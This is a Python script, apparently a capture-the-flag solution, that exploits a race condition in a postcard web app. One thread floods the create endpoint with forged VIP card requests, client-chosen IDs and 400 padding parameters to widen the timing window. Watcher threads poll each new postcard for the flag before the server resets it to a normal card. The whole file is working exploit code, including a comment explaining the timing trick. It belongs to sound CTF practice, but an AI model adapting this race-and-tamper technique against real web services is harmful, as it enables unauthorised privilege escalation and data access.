import requests
import threading
import time
import random

BASE = "https://web.kazet.cc:52025"
USERNAME = "test123456test123456"
PASSWORD = "test123456test123456"

GLOBAL_ID = ""
STOP = False
BIG_PAYLOAD = {}

HEX = "0123456789abcdef"

def generate_custom_id():
    def part(n):
        return ''.join(random.choice(HEX) for _ in range(n))
    return f"{part(8)}-{part(4)}-{part(4)}-{part(4)}-{part(12)}"

# For bigger race condition window
for i in range(200):
    BIG_PAYLOAD[f"title[p{i}]"] = f"value{i}"
    BIG_PAYLOAD[f"message[p{i}]"] = f"value{i}"

def make_session():
    s = requests.Session()
    r = s.post(BASE + "/login/", data={"username": USERNAME, "password": PASSWORD})
    print(f"Session made: {r.status_code}")
    return s


def spam_creator():
    s = make_session()
    global GLOBAL_ID
    while not STOP:
        new_id = generate_custom_id()

        data = {
            "title": "x",
            "message": "y",
            "card_type": "VIP",
            "id": new_id,
        }
        data.update(BIG_PAYLOAD)

        # IMPORTANT: if we update ID after making the request, we will never get the flag,
        # as spam_creator will wait for the answer and only then watchers will check card, 
        # which already will be NORMAL as server gives answer only after the full save().
        GLOBAL_ID = new_id 

        r = s.post(BASE + "/create/", data=data)
        print(f"New created: {r.status_code}")
        
        time.sleep(0.02)


def watcher():
    global STOP, GLOBAL_ID
    s = make_session()

    last_checked = None

    while not STOP:
        if GLOBAL_ID == last_checked:
            continue

        current_id = GLOBAL_ID
        last_checked = current_id

        url = f"/postcard/{current_id}"
        r = s.get(BASE + url)

        print(f"Watcher checking {current_id}: {r.status_code}")

        if "FLAG" in r.text:
            print("\n=== FLAG FOUND ===")
            print(r.text)
            STOP = True
            return

threads = []

for _ in range(1):
    t = threading.Thread(target=spam_creator)
    t.start()
    threads.append(t)

for i in range(3):
    t = threading.Thread(target=watcher)
    t.start()
    threads.append(t)

for t in threads:
    t.join()